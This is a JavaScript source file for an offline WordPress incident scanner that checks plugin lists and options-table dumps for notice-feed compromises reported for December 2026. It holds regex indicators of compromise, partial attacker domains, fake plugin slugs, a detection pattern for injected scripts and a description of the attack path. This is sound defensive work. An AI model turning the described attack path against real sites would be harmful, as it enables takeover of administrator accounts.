#!/usr/bin/env node
'use strict';
// Pregonero — did a plugin's dashboard notice feed bring an attacker into your
// WordPress? Reads a plugin list and/or the wp_options table (WP-CLI, a
// phpMyAdmin SQL export or `wp db query` output) and looks for the plugins
// whose remote notice feeds were poisoned in December 2026 (ExtendThemes/Kubio
// on 6 December, Popup Maker on 13 December), the notices they cached, the
// traces the attackers left in the database, and cached notices from any
// plugin that carry scripts. Offline. Zero dependencies. Never contacts a site.
(function (root, factory) {
  if (typeof module === 'object' && module.exports) module.exports = factory();
  else root.Pregonero = factory();
})(typeof self !== 'undefined' ? self : this, function () {
  var VERSION = '1.0.0';
  var SNAPSHOT = '2026-12-15';

  // ---------------------------------------------------------------- data
  // Every row is sourced in RESEARCH.md. "closed" = closed on WordPress.org,
  // as returned by api.wordpress.org on 2026-12-15 (no update can come from
  // the dashboard while a plugin is closed).
  var INCIDENTS = {
    extendthemes: { name: 'ExtendThemes / Kubio notice feeds', date: '2026-12-06', window: '5–7 December 2026', ref: 'https://labs.cloudsecurityalliance.org/research/csa-research-note-extendthemes-notice-feed-supply-chain-2026/' },
    popupmaker: { name: 'Popup Maker notice feed', date: '2026-12-13', window: 'from 13 December 2026 (start unknown)', ref: 'https://hol.org/blog/popup-maker-feed-compromise' }
  };
  var FEED_PLUGINS = [
    { slug: 'kubio', name: 'Kubio AI Page Builder', incident: 'extendthemes', max: '2.9.5', fixed: '2.9.5.1', closed: '2026-12-06', transients: ['kubio_remote_notifications'], hosts: ['kubiobuilder.com'] },
    { slug: 'colibri-page-builder', name: 'Colibri Page Builder', incident: 'extendthemes', max: '1.0.392', fixed: '1.0.392.1', closed: '2026-12-06', transients: [], hosts: ['extendthemes.com'] },
    { slug: 'mesmerize-companion', name: 'Mesmerize Companion', incident: 'extendthemes', max: '1.6.179', fixed: '1.6.179.1', closed: '2026-12-06', transients: ['mesmerize_notifications'], hosts: ['extendthemes.com'] },
    { slug: 'one-page-express-companion', name: 'One Page Express Companion', incident: 'extendthemes', max: '1.6.55', fixed: '1.6.55.1', closed: null, transients: [], hosts: ['extendthemes.com'] },
    { slug: 'materialis-companion', name: 'Materialis Companion', incident: 'extendthemes', max: '1.3.61', fixed: '1.3.61.1', closed: '2026-12-06', transients: [], hosts: ['extendthemes.com'] },
    { slug: 'siteleads', name: 'SiteLeads', incident: 'extendthemes', max: '1.3.0', fixed: '1.3.0.1', closed: '2026-12-06', transients: [], hosts: ['extendthemes.com'] },
    { slug: 'iconvert-email-marketer', name: 'iConvert Email Marketer', incident: 'extendthemes', max: '1.2.1', fixed: '1.2.1.1', closed: null, transients: [], hosts: ['extendthemes.com'] },
    { slug: 'iconvert-promoter', name: 'iConvert Promoter', incident: 'extendthemes', max: '1.3.0', fixed: '1.3.0.1', closed: '2026-12-06', transients: [], hosts: ['extendthemes.com'] },
    { slug: 'popup-maker', name: 'Popup Maker', incident: 'popupmaker', min: '1.17.1', max: '1.24.0', fixed: '1.25.0', closed: null, transients: ['pum_plugin_notices'], hosts: [] }
  ];
  var FAKE_PLUGINS = [
    { slug: 'wp-object-cache-ext', name: 'WP Object Cache Extension', incident: 'extendthemes' },
    { slug: 'wp-uploads-manager', name: 'WP Uploads Manager', incident: 'popupmaker' }
  ];
  // Strings published as indicators of compromise. Written so that this file
  // itself never contains the full attacker domain names.
  var IOCS = [
    { re: /kiingx+ross/i, label: 'kiingxross[.]com', incident: 'extendthemes' },
    { re: /wpopupmak(?:e)rr/i, label: 'wpopupmakerr[.]com', incident: 'popupmaker' },
    { re: /FZ_N10/, label: 'FZ_N10', incident: 'popupmaker' },
    { re: /pum-cache-repair/i, label: 'pum-cache-repair', incident: 'popupmaker' },
    { re: /wp-cron-health\.php/i, label: 'wp-cron-health.php', incident: 'popupmaker' },
    { re: /\bxjox[_-]/i, label: 'xjox_', incident: 'popupmaker' },
    { re: /wp-object-cache-ext/i, label: 'wp-object-cache-ext', incident: 'extendthemes' },
    { re: /wp-uploads-manager/i, label: 'wp-uploads-manager', incident: 'popupmaker' },
    { re: /cache-rebuild\.php/i, label: 'cache-rebuild.php', incident: 'extendthemes' }
  ];
  var OPTION_TRACES = [
    { re: /^_?wp_?[0-9a-f]{6}_hd$/i, key: 'trace.hd', incident: 'extendthemes' },
    { re: /^xjox_[0-9a-f]{6}_cfg$/i, key: 'trace.xjox', incident: 'popupmaker' }
  ];
  var SCRIPTISH = /<script\b|\bon(?:error|load|mouseover|focus|animationstart|toggle)\s*=|javascript:|createElement\(\s*\\?["']script|\beval\s*\(|\batob\s*\(|String\.fromCharCode|new\s+Function\s*\(/i;
  var NOTICE_NAME = /notic|notif|announce|promo|banner|message|news|remote|feed|offer|campaign/i;
  // Options that store scripts on purpose (header/footer snippets, custom HTML
  // widgets, the theme customizer, the dashboard news feed cache).
  var SCRIPT_STORES = /^(?:ihaf_|insert_headers|hfcm|wpcode|ins_|widget_custom_html|widget_text|theme_mods_|custom_css|_transient_feed_|_transient_timeout_|_site_transient_feed_|code_snippets|wpb_|elementor_|fl_builder)/i;

  // ---------------------------------------------------------------- versions
  function verParts(v) { return String(v || '').replace(/^v/i, '').split(/[.\-+]/).map(function (x) { var n = parseInt(x, 10); return isNaN(n) ? 0 : n; }); }
  function cmpVer(a, b) {
    var x = verParts(a), y = verParts(b), n = Math.max(x.length, y.length);
    for (var i = 0; i < n; i++) { var d = (x[i] || 0) - (y[i] || 0); if (d) return d < 0 ? -1 : 1; }
    return 0;
  }
  var VER_RE = /^v?\d+(?:\.\d+)*(?:[-+][\w.]+)?$/;

  // ---------------------------------------------------------------- parsing
  function normName(s) { return String(s || '').toLowerCase().replace(/&amp;/g, '&').replace(/[^a-z0-9]+/g, ' ').trim(); }
  function slugFromName(name) {
    var n = normName(name);
    var all = FEED_PLUGINS.concat(FAKE_PLUGINS);
    for (var i = 0; i < all.length; i++) {
      var k = normName(all[i].name);
      if (n === k || n.indexOf(k + ' ') === 0) return all[i].slug;
    }
    if (n === 'kubio' || n.indexOf('kubio ') === 0) return 'kubio';
    return null;
  }
  function unescapeMysql(s) {
    return s.replace(/\\(.)/g, function (m, c) { return c === 'n' ? '\n' : c === 't' ? '\t' : c === 'r' ? '\r' : c === '0' ? '\0' : c === 'Z' ? '\x1a' : c; });
  }
  function splitTable(line) { return line.trim().replace(/^\|/, '').replace(/\|$/, '').split('|').map(function (s) { return s.trim(); }); }

  // RFC 4180 CSV from position `pos`; returns records with the offset where each ends.
  function parseCsvRecords(text, pos) {
    var recs = [], row = [], cur = '', q = false, i = pos, start = pos;
    for (; i < text.length; i++) {
      var c = text[i];
      if (q) {
        if (c === '"' && text[i + 1] === '"') { cur += '"'; i++; } else if (c === '"') q = false; else cur += c;
      } else if (c === '"' && cur === '') q = true;
      else if (c === ',') { row.push(cur); cur = ''; }
      else if (c === '\n' || c === '\r') {
        if (c === '\r' && text[i + 1] === '\n') i++;
        row.push(cur); recs.push({ cells: row, start: start, end: i + 1 }); row = []; cur = ''; start = i + 1;
      } else cur += c;
    }
    if (cur !== '' || row.length) { row.push(cur); recs.push({ cells: row, start: start, end: text.length }); }
    return recs;
  }

  // SQL dump: INSERT INTO `wp_options` [(cols)] VALUES (...),(...);
  function parseSqlOptions(text) {
    var out = [];
    var re = /INSERT\s+(?:IGNORE\s+)?INTO\s+[`"]?(\w*options)[`"]?\s*(?:\(([^)]*)\))?\s*VALUES\s*/gi, m;
    while ((m = re.exec(text))) {
      var cols = m[2] ? m[2].split(',').map(function (s) { return s.replace(/[`"\s]/g, '').toLowerCase(); }) : ['option_id', 'option_name', 'option_value', 'autoload'];
      var iN = cols.indexOf('option_name'), iV = cols.indexOf('option_value'), iA = cols.indexOf('autoload');
      var i = re.lastIndex, n = text.length;
      while (i < n) {
        while (i < n && /[\s,]/.test(text[i])) i++;
        if (text[i] !== '(') break;
        i++;
        var vals = [];
        while (i < n) {
          while (i < n && /\s/.test(text[i])) i++;
          if (text[i] === "'") {
            var buf = ''; i++;
            while (i < n) {
              var ch = text[i];
              if (ch === '\\') { buf += text.substr(i, 2); i += 2; continue; }
              if (ch === "'" && text[i + 1] === "'") { buf += "\\'"; i += 2; continue; }
              if (ch === "'") { i++; break; }
              buf += ch; i++;
            }
            vals.push(unescapeMysql(buf));
          } else {
            var j = i; while (j < n && text[j] !== ',' && text[j] !== ')') j++;
            var raw = text.slice(i, j).trim(); vals.push(/^null$/i.test(raw) ? null : raw); i = j;
          }
          while (i < n && /\s/.test(text[i])) i++;
          if (text[i] === ',') { i++; continue; }
          if (text[i] === ')') { i++; break; }
          break;
        }
        if (iN >= 0 && vals[iN] != null) out.push({ name: vals[iN], value: iV >= 0 && vals[iV] != null ? vals[iV] : '', autoload: iA >= 0 ? vals[iA] : null, source: 'sql' });
        while (i < n && /\s/.test(text[i])) i++;
        if (text[i] === ';') break;
      }
      re.lastIndex = i;
    }
    return out;
  }

  function pluginFromRow(h, r, source) {
    var get = function (k) { var x = h.indexOf(k); return x >= 0 && r[x] != null ? String(r[x]).trim() : ''; };
    var name = get('name') || get('slug');
    if (!name || name === 'name') return null;
    var status = get('status') || null;
    if (status === 'dropin') return null;
    var slug = /^[a-z0-9][a-z0-9_.-]*$/.test(name) ? name : (slugFromName(name) || normName(name).replace(/ /g, '-'));
    return { slug: slug, name: get('title') || name, version: get('version') || null, status: status, source: source };
  }

  // Everything is accepted in one paste: plugin lists and option dumps, in any
  // order. Returns { plugins, options, formats }.
  function parseInput(text) {
    text = String(text == null ? '' : text).replace(/^\uFEFF/, '');
    var res = { plugins: [], options: [], formats: [] };
    var addFmt = function (f) { if (res.formats.indexOf(f) < 0) res.formats.push(f); };
    var t = text.trim();
    if (!t) return res;
    if (t[0] === '[' || t[0] === '{') {
      try {
        var j = JSON.parse(t);
        var lists = Array.isArray(j) ? [j] : Object.keys(j).map(function (k) { return j[k]; }).filter(Array.isArray);
        lists.forEach(function (arr) {
          arr.forEach(function (o) {
            if (!o || typeof o !== 'object') return;
            if ('option_name' in o) { res.options.push({ name: String(o.option_name), value: typeof o.option_value === 'string' ? o.option_value : JSON.stringify(o.option_value), autoload: o.autoload || null, source: 'json' }); addFmt('options-json'); }
            else if ('name' in o) { var keys = Object.keys(o); var p = pluginFromRow(keys, keys.map(function (k) { return o[k]; }), 'json'); if (p) { res.plugins.push(p); addFmt('plugins-json'); } }
          });
        });
        return finish(res);
      } catch (e) { /* not JSON: read as text */ }
    }
    if (/INSERT\s+(?:IGNORE\s+)?INTO\s+[`"]?\w*options[`"]?/i.test(text)) {
      var sql = parseSqlOptions(text);
      if (sql.length) { res.options = res.options.concat(sql); addFmt('options-sql'); }
    }
    var lines = text.split(/\r?\n/);
    var offsets = [], acc = 0;
    lines.forEach(function (l, k) { offsets[k] = acc; acc += l.length + 1; });
    var section = null, i = 0;
    var lineAt = function (pos) { var k = 0; while (k + 1 < offsets.length && offsets[k + 1] <= pos) k++; return k; };
    while (i < lines.length) {
      var raw = lines[i], l = raw.trim();
      if (/^INSERT\s/i.test(l)) { // skip the SQL statement (already read)
        while (i < lines.length && !/;\s*$/.test(lines[i])) i++;
        i++; continue;
      }
      var sh = /^###\s+([\w-]+)(?:\s+\(\d+\))?\s+###$/.exec(l);
      if (sh) { section = sh[1]; i++; continue; }
      if (section && /^wp-(?:plugins-active|plugins-inactive|mu-plugins)$/.test(section) && l && !/^\s/.test(raw)) {
        var pm = /^(.*?): (?:version: ([^,\s]+))?/.exec(l);
        if (pm && /version:/.test(l)) {
          var nm = pm[1].trim(), slug = slugFromName(nm) || normName(nm).replace(/ /g, '-');
          res.plugins.push({ slug: slug, name: nm, version: pm[2] && pm[2] !== '(undefined)' ? pm[2] : null, status: section === 'wp-plugins-active' ? 'active' : section === 'wp-mu-plugins' ? 'must-use' : 'inactive', source: 'site-health' });
          addFmt('plugins-site-health');
        }
        i++; continue;
      }
      if (!l || /^\+[-+]+\+$/.test(l)) { i++; continue; }
      // header detection: table | ... |, TSV or CSV
      var kind = null, cells = null, sep = null;
      if (l[0] === '|') { cells = splitTable(l); sep = 'table'; }
      else if (raw.indexOf('\t') >= 0) { cells = raw.split('\t').map(function (s) { return s.trim(); }); sep = 'tsv'; }
      else if (l.indexOf(',') >= 0) { cells = l.split(',').map(function (s) { return s.replace(/^"|"$/g, '').trim(); }); sep = 'csv'; }
      if (cells) {
        var lc = cells.map(function (s) { return s.toLowerCase(); });
        if (lc.indexOf('option_name') >= 0) kind = 'options';
        else if (lc.indexOf('name') >= 0 && (lc.indexOf('version') >= 0 || lc.indexOf('status') >= 0)) kind = 'plugins';
      }
      if (kind && sep === 'csv') {
        var recs = parseCsvRecords(text, offsets[i]);
        var h = recs[0].cells.map(function (s) { return s.trim().toLowerCase(); });
        var k2 = 1, endPos = recs[0].end;
        for (; k2 < recs.length; k2++) {
          var c = recs[k2].cells;
          if (c.length === 1 && c[0].trim() === '') { endPos = recs[k2].end; break; }
          var c0 = (c[0] || '').trim().toLowerCase();
          if (c0 === 'name' || c0 === 'option_name' || /^###/.test(c0)) { endPos = recs[k2].start; break; }
          if (c.length < 2) { endPos = recs[k2].start; break; }
          endPos = recs[k2].end;
          if (kind === 'options') { var iN = h.indexOf('option_name'), iV = h.indexOf('option_value'); if (c[iN]) res.options.push({ name: c[iN].trim(), value: iV >= 0 ? (c[iV] || '') : '', autoload: h.indexOf('autoload') >= 0 ? c[h.indexOf('autoload')] : null, source: 'csv' }); }
          else { var p2 = pluginFromRow(h, c, 'csv'); if (p2) res.plugins.push(p2); }
        }
        addFmt(kind + '-csv');
        var ni = endPos >= text.length ? lines.length : lineAt(endPos);
        if (ni < lines.length && offsets[ni] < endPos) ni++;
        i = Math.max(i + 1, ni);
        continue;
      }
      if (kind) {
        var hdr = cells.map(function (s) { return s.toLowerCase(); }), last = null;
        i++;
        while (i < lines.length) {
          var rl = lines[i], rt = rl.trim();
          if (sep === 'table') {
            if (/^\+[-+]+\+$/.test(rt)) { i++; continue; }
            if (rt[0] !== '|') break;
            var rc = splitTable(rt);
            if (rc.length > hdr.length) { var extra = rc.length - hdr.length; var vi = hdr.indexOf('option_value'); if (vi >= 0) rc.splice(vi, extra + 1, rc.slice(vi, vi + extra + 1).join('|')); }
            if (kind === 'options') { var oN = hdr.indexOf('option_name'), oV = hdr.indexOf('option_value'); if (rc[oN]) res.options.push(last = { name: rc[oN], value: oV >= 0 ? rc[oV] || '' : '', source: 'table' }); }
            else { var p3 = pluginFromRow(hdr, rc, 'wp-cli'); if (p3) res.plugins.push(p3); }
            i++; continue;
          }
          // TSV: rows with tabs; a line without a tab continues the previous value
          if (!rt) { i++; break; }
          if (rl.indexOf('\t') < 0) {
            if (kind === 'options' && last) { last.value += '\n' + rl; i++; continue; }
            break;
          }
          var tc = rl.split('\t');
          var tl = tc.map(function (s) { return s.trim().toLowerCase(); });
          if (tl.indexOf('option_name') >= 0 || (tl.indexOf('name') >= 0 && tl.indexOf('version') >= 0)) break;
          if (kind === 'options') {
            var tN = hdr.indexOf('option_name'), tV = hdr.indexOf('option_value');
            if (tc.length > hdr.length && tV >= 0) tc.splice(tV, tc.length - hdr.length + 1, tc.slice(tV, tV + tc.length - hdr.length + 1).join('\t'));
            if (tc[tN]) res.options.push(last = { name: tc[tN].trim(), value: tV >= 0 ? unescapeMysql(tc[tV] || '') : '', source: 'tsv' });
          } else { var p4 = pluginFromRow(hdr, tc, 'wp-cli'); if (p4) res.plugins.push(p4); }
          i++;
        }
        addFmt(kind + '-' + sep);
        continue;
      }
      // plain "slug version" lines
      var pl = /^([a-z0-9][a-z0-9_-]*)\s*[:=@ ]\s*(v?\d+(?:\.\d+)+)$/.exec(l);
      if (pl) { res.plugins.push({ slug: pl[1], name: pl[1], version: pl[2].replace(/^v/, ''), status: null, source: 'text' }); addFmt('plugins-text'); }
      i++;
    }
    return finish(res);
  }
  function finish(res) {
    var seen = {};
    res.plugins = res.plugins.filter(function (p) { var k = p.slug.toLowerCase(); if (seen[k]) return false; seen[k] = 1; return true; });
    var so = {};
    res.options = res.options.filter(function (o) { if (so[o.name]) return false; so[o.name] = 1; return true; });
    return res;
  }

  // ---------------------------------------------------------------- analysis
  function hostsIn(s) {
    var out = [], re = /(?:https?:)?\\?\/\\?\/([a-z0-9][a-z0-9.-]*\.[a-z]{2,})/gi, m;
    while ((m = re.exec(s))) { var h = m[1].toLowerCase().replace(/\.$/, ''); if (out.indexOf(h) < 0) out.push(h); }
    return out;
  }
  function defang(h) { return h.replace(/\.(?=[^.]+$)/, '[.]'); }
  function iocsIn(s) {
    var out = [];
    IOCS.forEach(function (x) { if (x.re.test(s) && out.indexOf(x) < 0) out.push(x); });
    return out;
  }
  function transientName(optName) {
    var m = /^_(site_)?transient_(?!timeout_)(.+)$/.exec(optName);
    return m ? m[2] : null;
  }
  function activeFromOption(value) {
    var out = [], re = /([A-Za-z0-9_.-]+)\/[A-Za-z0-9_.-]+\.php/g, m;
    while ((m = re.exec(value))) { var s = m[1].toLowerCase(); if (out.indexOf(s) < 0) out.push(s); }
    re = /s:\d+:"([A-Za-z0-9_.-]+\.php)"/g;
    while ((m = re.exec(value))) { var s2 = m[1].replace(/\.php$/, '').toLowerCase(); if (out.indexOf(s2) < 0 && !/\//.test(m[1])) out.push(s2); }
    return out;
  }
  function snippet(s, re) {
    var m = re.exec(s); if (!m) return s.slice(0, 120);
    var a = Math.max(0, m.index - 40), b = Math.min(s.length, m.index + 80);
    return (a ? '…' : '') + s.slice(a, b).replace(/\s+/g, ' ') + (b < s.length ? '…' : '');
  }

  function analyze(text, opts) {
    opts = opts || {};
    var parsed = typeof text === 'object' && text && text.plugins ? text : parseInput(text);
    var F = [];
    var add = function (key, level, vars, extra) { var f = { key: key, level: level, vars: vars || {} }; if (extra) for (var k in extra) f[k] = extra[k]; F.push(f); return f; };
    var incidents = {}, exposedPlugins = [], transientsToDelete = [], hostsToBlock = [];
    var noteIncident = function (id) { incidents[id] = true; };
    var bySlug = {};
    parsed.plugins.forEach(function (p) { bySlug[p.slug.toLowerCase()] = p; });

    // 1) plugins
    FEED_PLUGINS.forEach(function (fp) {
      var p = bySlug[fp.slug];
      if (!p) return;
      var v = { name: fp.name, slug: fp.slug, version: p.version || '?', fixed: fp.fixed, max: fp.max, min: fp.min || null, closed: fp.closed, incident: fp.incident, status: p.status || '' };
      fp.transients.forEach(function (t) { if (transientsToDelete.indexOf(t) < 0) transientsToDelete.push(t); });
      if (!p.version) { add('plugin.noversion', 'check', v, { incident: fp.incident, plugin: fp.slug }); exposedPlugins.push(fp); fp.hosts.forEach(function (h) { if (hostsToBlock.indexOf(h) < 0) hostsToBlock.push(h); }); noteIncident(fp.incident); return; }
      var inRange = cmpVer(p.version, fp.max) <= 0 && (!fp.min || cmpVer(p.version, fp.min) >= 0);
      if (inRange) {
        add(fp.closed ? 'plugin.affected.closed' : 'plugin.affected', 'fix', v, { incident: fp.incident, plugin: fp.slug });
        exposedPlugins.push(fp); noteIncident(fp.incident);
        fp.hosts.forEach(function (h) { if (hostsToBlock.indexOf(h) < 0) hostsToBlock.push(h); });
      } else if (fp.min && cmpVer(p.version, fp.min) < 0) {
        add('plugin.old', 'check', v, { incident: fp.incident, plugin: fp.slug }); noteIncident(fp.incident);
      } else {
        add(fp.closed ? 'plugin.fixed.closed' : 'plugin.fixed', fp.closed ? 'check' : 'ok', v, { incident: fp.incident, plugin: fp.slug });
        if (fp.closed) fp.hosts.forEach(function (h) { if (hostsToBlock.indexOf(h) < 0) hostsToBlock.push(h); });
      }
    });
    FAKE_PLUGINS.forEach(function (fk) {
      var p = bySlug[fk.slug];
      if (p) { add('fake.plugin', 'fix', { name: fk.name, slug: fk.slug, version: p.version || '?', status: p.status || '' }, { ioc: true, incident: fk.incident }); noteIncident(fk.incident); }
    });

    // 2) options
    var activeDb = null;
    parsed.options.forEach(function (o) {
      var name = o.name, val = String(o.value || '');
      if (name === 'active_plugins') activeDb = activeFromOption(val);
      OPTION_TRACES.forEach(function (tr) {
        if (tr.re.test(name)) { add(tr.key, 'fix', { option: name }, { ioc: true, incident: tr.incident }); noteIncident(tr.incident); }
      });
      var tn = transientName(name);
      var known = tn && FEED_PLUGINS.filter(function (fp) { return fp.transients.indexOf(tn) >= 0; })[0];
      var iocs = name === 'active_plugins' ? [] : iocsIn(name + '\n' + val);
      if (iocs.length) {
        iocs.forEach(function (x) { noteIncident(x.incident); });
        add('opt.ioc', 'fix', { option: name, iocs: iocs.map(function (x) { return x.label; }).join(', '), sample: snippet(val, iocs[0].re) }, { ioc: true, incident: iocs[0].incident });
        if (tn && transientsToDelete.indexOf(tn) < 0) transientsToDelete.push(tn);
        return;
      }
      var scripty = SCRIPTISH.test(val);
      if (known) {
        if (transientsToDelete.indexOf(tn) < 0) transientsToDelete.push(tn);
        if (scripty) add('notice.script', 'fix', { option: name, plugin: known.name, hosts: hostsIn(val).map(defang).join(', '), sample: snippet(val, SCRIPTISH) }, { incident: known.incident, ioc: true });
        else add('notice.cached', 'info', { option: name, plugin: known.name, bytes: val.length });
        noteIncident(known.incident);
        return;
      }
      if (!scripty) return;
      if (SCRIPT_STORES.test(name)) { add('opt.scriptstore', 'info', { option: name, hosts: hostsIn(val).map(defang).join(', ') }); return; }
      if (tn && NOTICE_NAME.test(tn)) {
        add('notice.generic', 'fix', { option: name, hosts: hostsIn(val).map(defang).join(', '), sample: snippet(val, SCRIPTISH) });
        if (transientsToDelete.indexOf(tn) < 0) transientsToDelete.push(tn);
        return;
      }
      add('opt.script', 'check', { option: name, hosts: hostsIn(val).map(defang).join(', '), sample: snippet(val, SCRIPTISH) });
    });

    // 3) active_plugins in the database against the plugin list
    if (activeDb) {
      FAKE_PLUGINS.forEach(function (fk) {
        if (activeDb.indexOf(fk.slug) >= 0 && !bySlug[fk.slug]) { add('fake.active', 'fix', { name: fk.name, slug: fk.slug }, { ioc: true, incident: fk.incident }); noteIncident(fk.incident); }
      });
      FEED_PLUGINS.forEach(function (fp) {
        if (activeDb.indexOf(fp.slug) >= 0 && !bySlug[fp.slug]) {
          add('plugin.activedb', 'check', { name: fp.name, slug: fp.slug, max: fp.max, min: fp.min || null, fixed: fp.fixed }, { incident: fp.incident, plugin: fp.slug });
          noteIncident(fp.incident);
          fp.transients.forEach(function (t) { if (transientsToDelete.indexOf(t) < 0) transientsToDelete.push(t); });
        }
      });
      var listed = parsed.plugins.filter(function (p) { return p.source === 'wp-cli' || p.source === 'csv' || p.source === 'json' || p.source === 'site-health'; });
      if (listed.length) {
        var hidden = activeDb.filter(function (s) { return !bySlug[s] && !FAKE_PLUGINS.some(function (f) { return f.slug === s; }); });
        if (hidden.length) add('plugin.hidden', 'check', { slugs: hidden.join(', '), n: hidden.length });
      }
    }

    if (!parsed.plugins.length && !parsed.options.length) add('input.empty', 'info', {});
    else {
      if (parsed.plugins.length && !parsed.options.length) add('input.noopts', 'info', { n: parsed.plugins.length });
      if (parsed.options.length && !parsed.plugins.length && !activeDb) add('input.noplugins', 'info', { n: parsed.options.length });
      if (!F.some(function (f) { return f.level === 'fix' || f.level === 'check' || f.key.indexOf('plugin.') === 0; }) && parsed.plugins.length) add('plugins.none', 'ok', { n: parsed.plugins.length });
      if (parsed.options.length && !F.some(function (f) { return f.ioc || (/^opt\.|^notice\.|^trace\./.test(f.key) && f.key !== 'notice.cached'); })) add('opts.clean', 'ok', { n: parsed.options.length });
    }

    var order = { fix: 0, check: 1, info: 2, ok: 3 };
    F.sort(function (a, b) { return (order[a.level] - order[b.level]) || ((b.ioc ? 1 : 0) - (a.ioc ? 1 : 0)); });
    var compromised = F.some(function (f) { return f.ioc; });
    var verdict = compromised ? 'compromised' : F.some(function (f) { return f.level === 'fix'; }) ? 'exposed' : F.some(function (f) { return f.level === 'check'; }) ? 'check' : (parsed.plugins.length || parsed.options.length) ? 'ok' : 'empty';
    var result = {
      tool: 'pregonero', version: VERSION, snapshot: SNAPSHOT, verdict: verdict,
      counts: { plugins: parsed.plugins.length, options: parsed.options.length },
      formats: parsed.formats, incidents: Object.keys(incidents), findings: F,
      exposed: exposedPlugins.map(function (p) { return p.slug; }),
      transients: transientsToDelete, blockHosts: hostsToBlock
    };
    result.steps = plan(result);
    result.muPlugin = hostsToBlock.length ? muPlugin(hostsToBlock) : null;
    return result;
  }

  // ---------------------------------------------------------------- the plan
  var W = 'wp --skip-plugins --skip-themes';
  function plan(r) {
    var s = [];
    var updates = r.exposed.map(function (slug) { return FEED_PLUGINS.filter(function (f) { return f.slug === slug; })[0]; });
    var openUpd = updates.filter(function (f) { return !f.closed; });
    var closedUpd = updates.filter(function (f) { return f.closed; });
    var delT = r.transients.map(function (t) { return W + ' transient delete ' + t; });
    if (r.verdict === 'compromised') {
      s.push({ key: 'step.noadmin' });
      if (openUpd.length || closedUpd.length) s.push({ key: 'step.contain', cmds: openUpd.map(function (f) { return W + ' plugin update ' + f.slug + ' --version=' + f.fixed; }).concat(closedUpd.map(function (f) { return W + ' plugin deactivate ' + f.slug; })) });
      s.push({ key: 'step.purge', cmds: delT.concat([W + ' cache flush']) });
      s.push({ key: 'step.investigate', cmds: investigateCmds() });
      s.push({ key: 'step.clean' });
      s.push({ key: 'step.rotate', cmds: [W + ' config shuffle-salts'] });
      s.push({ key: 'step.wider' });
    } else if (r.verdict === 'exposed') {
      s.push({ key: 'step.noadmin2' });
      if (openUpd.length) s.push({ key: 'step.update', cmds: openUpd.map(function (f) { return W + ' plugin update ' + f.slug + ' --version=' + f.fixed; }) });
      if (closedUpd.length) s.push({ key: 'step.closed', vars: { names: closedUpd.map(function (f) { return f.name; }).join(', ') } });
      s.push({ key: 'step.purge', cmds: (delT.length ? delT : [W + ' transient delete --all']).concat([W + ' cache flush']) });
      s.push({ key: 'step.quickcheck', cmds: investigateCmds() });
      s.push({ key: 'step.ifsigns' });
    } else if (r.verdict === 'check') {
      if (delT.length) s.push({ key: 'step.purge', cmds: delT.concat([W + ' cache flush']) });
      s.push({ key: 'step.reviewchecks' });
      s.push({ key: 'step.quickcheck', cmds: investigateCmds() });
    } else if (r.verdict === 'ok') {
      s.push({ key: 'step.ok' });
    }
    return s;
  }
  function investigateCmds() {
    return [
      'P=$(' + W + ' db prefix)',
      W + ' db query "SELECT u.ID, u.user_login, u.user_email, u.user_registered FROM ${P}users u JOIN ${P}usermeta m ON m.user_id = u.ID WHERE m.meta_key = \'${P}capabilities\' AND m.meta_value LIKE \'%administrator%\' ORDER BY u.user_registered"',
      W + ' db query "SELECT option_name FROM ${P}options WHERE option_name REGEXP \'^_?wp_?[0-9a-f]{6}_hd$|^xjox_\'"',
      'ls -la wp-content/mu-plugins/ wp-content/plugins/'
    ];
  }

  function muPlugin(hosts) {
    var list = hosts.map(function (h) { return "'" + h.replace(/[^a-z0-9.-]/gi, '') + "'"; }).join(', ');
    return [
      '<?php',
      '/**',
      ' * Plugin Name: Block plugin notice feeds',
      ' * Description: Stops WordPress from fetching anything from the hosts below (dashboard notice feeds that were poisoned in December 2026). Made with Pregonero. Delete this file when the plugins are fixed or removed.',
      ' */',
      "add_filter( 'pre_http_request', function ( $pre, $args, $url ) {",
      '\t$blocked = array( ' + list + ' );',
      "\t$host    = strtolower( (string) wp_parse_url( $url, PHP_URL_HOST ) );",
      '\tforeach ( $blocked as $b ) {',
      "\t\tif ( $host === $b || substr( $host, -strlen( '.' . $b ) ) === '.' . $b ) {",
      "\t\t\treturn new WP_Error( 'notice_feed_blocked', 'Blocked request to ' . $host );",
      '\t\t}',
      '\t}',
      '\treturn $pre;',
      '}, 10, 3 );',
      ''
    ].join('\n');
  }

  // ---------------------------------------------------------------- messages
  function fill(s, v) { return s.replace(/\{(\w+)\}/g, function (m, k) { return v && v[k] != null && v[k] !== '' ? String(v[k]) : '—'; }); }
  var MSG = {
    en: {
      verdict: { compromised: 'Signs of the attack are in your database: treat the site as broken into', exposed: 'You run a plugin whose notice feed was poisoned: update it from outside the dashboard now', check: 'Nothing conclusive, but some things need a look', ok: 'No affected plugin and no poisoned notice found', empty: 'Nothing to read yet' },
      level: { fix: 'FIX', check: 'CHECK', info: 'INFO', ok: 'OK' },
      'plugin.affected': ['{name} {version} shows notices from its vendor\'s server, and that feed was poisoned', 'Versions {min}…{max} are affected. When an administrator opens the dashboard, the notice can run the attacker\'s script with the administrator\'s rights: new hidden admins, a fake plugin installed. Opening wp-admin to update is exactly what triggers it.', 'Update to {fixed} or later from outside the dashboard (command in the plan below), then delete the cached notice.'],
      'plugin.affected.closed': ['{name} {version} is affected and is closed on WordPress.org since {closed}', 'Versions up to {max} render the vendor\'s remote notices without escaping them; the feed was poisoned on 5–7 December 2026. The plugin is closed, so your dashboard will not offer the update.', 'Do not open wp-admin as an administrator until the feed is blocked: use the must-use plugin below, delete the cached notice, and get version {fixed} or later from the vendor (or deactivate the plugin if you can live without it).'],
      'plugin.fixed': ['{name} {version} is past the affected versions', 'The notice-feed fix is in {fixed}.', 'Nothing to do for the feed. If you opened wp-admin with an older version during the attack window, still run the quick checks.'],
      'plugin.fixed.closed': ['{name} {version} has the fix, but the plugin is closed on WordPress.org since {closed}', 'A closed plugin gets no updates from WordPress.org until it reopens. The fix for the notice feed is in {fixed}.', 'Keep it as it is or replace it; the must-use plugin below stops it from reaching its vendor\'s server in the meantime.'],
      'plugin.old': ['{name} {version} is older than the affected range', 'Versions below {min} still fetch the remote notices but strip this script (Wordfence, as reported). It is still very old.', 'Update to {fixed} or later from outside the dashboard.'],
      'plugin.noversion': ['{name} is installed, but the list has no version', 'Without a version Pregonero cannot tell whether it is affected (up to {max}; fixed in {fixed}).', 'Paste the list again with versions: wp plugin list --fields=name,status,version'],
      'plugin.activedb': ['{name} is active according to the database (active_plugins), version unknown', 'Affected: up to {max}; fixed in {fixed}.', 'Paste the plugin list with versions to know.'],
